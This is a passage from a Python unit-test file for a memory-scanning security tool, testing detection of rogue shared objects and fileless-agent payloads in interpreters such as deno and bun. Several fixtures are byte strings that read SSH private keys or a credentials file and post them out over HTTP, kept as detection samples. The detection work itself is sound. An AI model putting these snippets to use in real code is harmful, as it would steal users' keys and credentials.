            self.assertTrue(has_so and so_f[0].rule_id == "mem.rogue_shared_object")
            real_match = rules.VmaEntry(0x7f0000, 0x7f4000, "r-xp", 0, "08:01", 111, "/usr/lib/libok.so")
            so_ok, has_ok = insp._collect_rogue_so_findings([real_match], "/usr/bin/app")
            self.assertEqual(so_ok, [])
            self.assertFalse(has_ok)

    def test_wave1c_interpreter_expansion_deno_bun_and_markers(self):
        self.assertIn("deno", rules.INTERPRETER_NAMES)
        self.assertIn("bun", rules.INTERPRETER_NAMES)

        payload_ssh = b"eval(code); data = open('~/.ssh/id_ed25519').read(); requests.post(u, data=data)"
        f_ssh = rules.analyze_interpreter_memory_privacy_safe(payload_ssh)
        self.assertEqual(len(f_ssh), 1)
        self.assertEqual(f_ssh[0].rule_id, "mem.ai_apt_fileless_agent")

        payload_cred = b"base64.b64decode(x); open('.credentials.json').read(); httpx.post(u)"
        f_cred = rules.analyze_interpreter_memory_privacy_safe(payload_cred)
        self.assertEqual(len(f_cred), 1)
        self.assertEqual(f_cred[0].rule_id, "mem.ai_apt_fileless_agent")

        # Benign Python usage must remain clean.
        self.assertEqual(
            rules.analyze_interpreter_memory_privacy_safe(b"requests.get('https://example.com') # safe HTTP fetch"),
            [],
        )
        self.assertEqual(
            rules.analyze_interpreter_memory_privacy_safe(b"Docs mention id_ed25519 and httpx async requests"),
            [],
        )

        # Raw exec IOC covers .ssh/id_ed25519.
        raw_exec_f = rules.analyze_anon_exec_bytes(b"\x90" * 64 + b".ssh/id_ed25519\x00", [], is_rwx=False)
        self.assertTrue(any(f.rule_id == "mem.anon_exec_obfuscated_payload" for f in raw_exec_f))

        # _inspect_interpreter_ram actually enters scanning for deno and bun.
        insp = mem_inspector.LiveMemoryInspector()
        rw_vma = rules.VmaEntry(0x500000, 0x504000, "rw-p", 0, "00:00", 0, "")
        with (
            patch.object(mem_inspector, "_collect_resident_pages", return_value=[0x500000]),
            patch.object(mem_inspector, "_vm_readv_pages", return_value=({0x500000: payload_ssh}, 0)),
        ):
            for interp in ("/usr/local/bin/deno", "/home/alice/.bun/bin/bun"):
                f_int, used = insp._inspect_interpreter_ram(os.getpid(), "/nonexistent", interp, [rw_vma], 3)
                self.assertTrue(used, interp)
                self.assertTrue(any(f.rule_id == "mem.ai_apt_fileless_agent" for f in f_int), interp)


if __name__ == "__main__":
    unittest.main()
